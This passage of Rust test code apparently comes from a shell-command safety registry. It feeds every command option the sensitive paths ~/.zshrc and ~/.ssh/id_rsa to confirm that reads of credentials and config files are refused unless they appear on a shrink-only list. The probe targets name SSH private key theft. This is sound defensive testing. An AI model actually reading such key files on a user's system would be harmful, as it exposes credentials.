        first_arg_valued: &cmd.first_arg_valued,
        first_arg_sample: sample_first_arg_token(&cmd.first_arg),
    });
    if let Some(fb) = &cmd.fallback {
        scopes.push(ValuedProbeScope {
            label: cmd.name.clone(),
            before_sub: None,
            after_sub: String::new(),
            prefix: Vec::new(),
            valued: &fb.valued,
            optional: &fb.optional_valued,
            word: &fb.optional_word,
            first_arg_valued: &[],
            first_arg_sample: None,
        });
    }
    if let Some(wrapper) = &cmd.wrapper {
        for sub in &cmd.sub {
            if sub.candidate.unwrap_or(false) || sub.deny.unwrap_or(false) {
                continue;
            }
            let label = format!("{} {}", cmd.name, sub.name);
            let mut req = Vec::new();
            if let Some(guard) = &sub.guard {
                req.push(guard.clone());
            } else if let Some(first) = sub.require_any.first() {
                req.push(first.clone());
            }
            scopes.push(ValuedProbeScope {
                label,
                before_sub: Some(cmd.name.as_str()),
                after_sub: sub.name.clone(),
                prefix: req,
                valued: &wrapper.valued,
                optional: &[],
                word: &[],
                first_arg_valued: &[],
                first_arg_sample: None,
            });
        }
    }
    collect_sub_valued_scopes(&cmd.name, &cmd.sub, &mut scopes);
    scopes
}

fn probe_valued_option_target(
    scope: &ValuedProbeScope<'_>,
    flag: &str,
    sep: char,
    first_arg: &str,
    req_str: &str,
    target: &str,
) -> Option<crate::verdict::SafetyLevel> {
    use crate::verdict::Verdict;

    let base = if let Some(cmd_name) = scope.before_sub {
        format!("{cmd_name} {flag}{sep}{target} {}{req_str}", scope.after_sub)
    } else {
        format!("{}{first_arg}{req_str} {flag}{sep}{target}", scope.label)
    };
    if let Verdict::Allowed(lvl) = crate::command_verdict(&base) {
        return Some(lvl);
    }
    let with_pos = format!("{base} ./x");
    if let Verdict::Allowed(lvl) = crate::command_verdict(&with_pos) {
        return Some(lvl);
    }
    None
}

fn scan_scope_valued_options(scope: &ValuedProbeScope<'_>, scan: &mut ValuedProbeScan) {
    use crate::verdict::SafetyLevel;

    let req_str = if scope.prefix.is_empty() { String::new() } else { format!(" {}", scope.prefix.join(" ")) };
    let flags = scope
        .valued
        .iter()
        .map(|f| (f, ' ', false))
        .chain(scope.optional.iter().map(|f| (f, '=', false)))
        .chain(scope.word.iter().map(|f| (f, ' ', false)))
        .chain(scope.first_arg_valued.iter().map(|f| (f, ' ', true)));
    for (flag, sep, needs_first_arg) in flags {
        let first_arg = if needs_first_arg {
            let Some(sample) = &scope.first_arg_sample else { continue };
            format!(" {sample}")
        } else {
            String::new()
        };
        scan.total_probed += 1;
        let mut best: Option<SafetyLevel> = None;
        let mut all_mask = 0u8;
        let mut read_mask = 0u8;
        for (bit, target) in [(1u8, "~/.zshrc"), (2u8, "~/.ssh/id_rsa")] {
            if let Some(lvl) = probe_valued_option_target(scope, flag, sep, &first_arg, &req_str, target) {
                all_mask |= bit;
                best = Some(best.map_or(lvl, |prev| prev.min(lvl)));
                if matches!(lvl, SafetyLevel::Inert | SafetyLevel::SafeRead) {
                    read_mask |= bit;
                }
            }
        }
        if let Some(lvl) = best {
            let key = (scope.label.clone(), flag.clone());
            scan.all_hits
                .entry(key.clone())
                .and_modify(|(prev, mask)| {
                    *prev = (*prev).min(lvl);
                    *mask |= all_mask;
                })
                .or_insert((lvl, all_mask));
            if read_mask != 0 {
                scan.reading.entry(key).and_modify(|mask| *mask |= read_mask).or_insert(read_mask);
            }
        }
    }
}

fn scan_all_valued_options() -> ValuedProbeScan {
    use super::types::TomlFile;

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    collect_toml_files(&root, &mut files);
    files.sort();

    let mut scan = ValuedProbeScan { total_probed: 0, all_hits: Default::default(), reading: Default::default() };
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            if cmd.candidate.unwrap_or(false) {
                continue;
            }
            for scope in collect_cmd_valued_scopes(cmd) {
                scan_scope_valued_options(&scope, &mut scan);
            }
        }
    }
    scan
}

fn probe_mask_name(mask: u8) -> &'static str {
    match mask {
        1 => "zshrc",
        2 => "id_rsa",
        3 => "both",
        _ => unreachable!("non-empty bitmask"),
    }
}

fn parse_probe_mask(raw: &str) -> u8 {
    match raw {
        "zshrc" => 1,
        "id_rsa" => 2,
        "both" => 3,
        other => panic!("unexpected probe mask {other:?}"),
    }
}

fn write_reading_valued_probe_fixture(scan: &ValuedProbeScan) {
    use crate::verdict::SafetyLevel;

    let inert = scan.all_hits.values().filter(|(l, _)| *l == SafetyLevel::Inert).count();
    let read = scan.all_hits.values().filter(|(l, _)| *l == SafetyLevel::SafeRead).count();
    let write = scan.all_hits.values().filter(|(l, _)| *l == SafetyLevel::SafeWrite).count();
    let short_all = scan.all_hits.keys().filter(|(_, f)| !f.starts_with("--") && f.starts_with('-')).count();
    let short_read = scan.reading.keys().filter(|(_, f)| !f.starts_with("--") && f.starts_with('-')).count();
    let both_read = scan.reading.values().filter(|&&m| m == 3).count();
    let zshrc_only = scan.reading.values().filter(|&&m| m == 1).count();
    let id_rsa_only = scan.reading.values().filter(|&&m| m == 2).count();
    let cmds_all: std::collections::HashSet<&str> = scan.all_hits.keys().map(|(s, _)| s.split(' ').next().unwrap_or(s)).collect();
    let cmds_read: std::collections::HashSet<&str> = scan.reading.keys().map(|(s, _)| s.split(' ').next().unwrap_or(s)).collect();
    eprintln!(
        "SHAPE total_probed={} all_approved={} (cmds={} short={short_all}) inert={inert} safe_read={read} safe_write={write} reading_total={} (cmds={} short={short_read} both={both_read} zshrc_only={zshrc_only} id_rsa_only={id_rsa_only})",
        scan.total_probed,
        scan.all_hits.len(),
        cmds_all.len(),
        scan.reading.len(),
        cmds_read.len(),
    );
    let mut out = String::from(
        "# Reading-level (Inert / SafeRead) valued options approved when given ~/.zshrc or ~/.ssh/id_rsa.\n\
         # Guard: registry::tests::every_reading_valued_option_refuses_sensitive_paths_unless_listed.\n\
         # Shrink-only ratchet: newly approved options or widened masks fail; newly gated options must shrink or be deleted.\n\
         # scope\tflag\tprobes\n",
    );
    for ((scope, flag), mask) in &scan.reading {
        out.push_str(&format!("{scope}\t{flag}\t{}\n", probe_mask_name(*mask)));
    }
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/reading_valued_option_probe.tsv");
    std::fs::write(&path, out).expect("write fixture");
}

/// Name-ignoring valued-option probe for reading-only levels (`Inert` and `SafeRead`).
///
/// `a_path_named_flag_records_its_facet_profile` selects flags by name (`dir`/`path`/`file`/`folder`),
/// so options like `--report-html`, `-g`, `--entitlements`, or `--key` were invisible to it. This
/// guard ignores option names: every valued/optional_valued/optional_word/first_arg_valued option of
/// every command and subcommand is fed both `~/.zshrc` and `~/.ssh/id_rsa` (with and without a safe
/// trailing positional). Every reading-level (`Inert` / `SafeRead`) approval must either be gated or
/// appear in `tests/fixtures/reading_valued_option_probe.tsv` with its approved target mask
/// (`both`, `zshrc`, or `id_rsa`), and that list may only shrink.
#[test]
fn every_reading_valued_option_refuses_sensitive_paths_unless_listed() {
    // `node --check` approves only a file that exists, so the probed files exist in a home of the
    // test's own and the answer does not depend on what the running machine's home holds.
    let home = tempfile::tempdir().expect("tempdir");
    std::fs::create_dir_all(home.path().join(".ssh")).expect("ssh dir");
    for file in [".zshrc", ".ssh/id_rsa"] {
        std::fs::write(home.path().join(file), "").expect("probe file");
    }
    let _home = crate::pathctx::enter_home(home.path().canonicalize().expect("canon").to_str().expect("utf8").to_string());
    let scan = scan_all_valued_options();
    assert!(scan.total_probed > 10_000, "only {} valued options probed", scan.total_probed);

    if std::env::var_os("UPDATE_READING_VALUED_PROBE").is_some() {
        write_reading_valued_probe_fixture(&scan);
        return;
    }

    let fixture = include_str!("../../tests/fixtures/reading_valued_option_probe.tsv");
    let listed: std::collections::BTreeMap<(String, String), u8> = fixture
        .lines()
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(|l| {
            let mut parts = l.split('\t');
            let scope = parts.next().expect("scope");
            let flag = parts.next().expect("flag");
            let mask = parse_probe_mask(parts.next().expect("probes"));
            assert!(parts.next().is_none(), "extra column in {l}");
            ((scope.to_string(), flag.to_string()), mask)
        })
        .collect();

    let mut widened = Vec::new();
    for (key, &mask) in &scan.reading {
        let allowed = listed.get(key).copied().unwrap_or(0);
        let extra = mask & !allowed;
        if extra != 0 {
            let prev = if allowed == 0 { "none" } else { probe_mask_name(allowed) };
            widened.push(format!("  {}\t{}\tnew={} (listed={prev})", key.0, key.1, probe_mask_name(extra)));
        }
    }
    assert!(
        widened.is_empty(),
        "reading-level valued options approved ~/.zshrc or ~/.ssh/id_rsa beyond fixture ({}) — gate them or promote to SafeWrite:\n{}",
        widened.len(),
        widened.join("\n"),
    );

    let mut stale = Vec::new();
    for (key, &allowed) in &listed {
        let actual = scan.reading.get(key).copied().unwrap_or(0);
        let gone = allowed & !actual;
        if gone != 0 {
            let now = if actual == 0 { "refused/SafeWrite" } else { probe_mask_name(actual) };
            stale.push(format!("  {}\t{}\tgone={} (actual={now})", key.0, key.1, probe_mask_name(gone)));
        }
    }
    assert!(
        stale.is_empty(),
        "listed in tests/fixtures/reading_valued_option_probe.tsv but now refused or SafeWrite ({}) — shrink or delete them:\n{}",
        stale.len(),
        stale.join("\n"),
    );
}
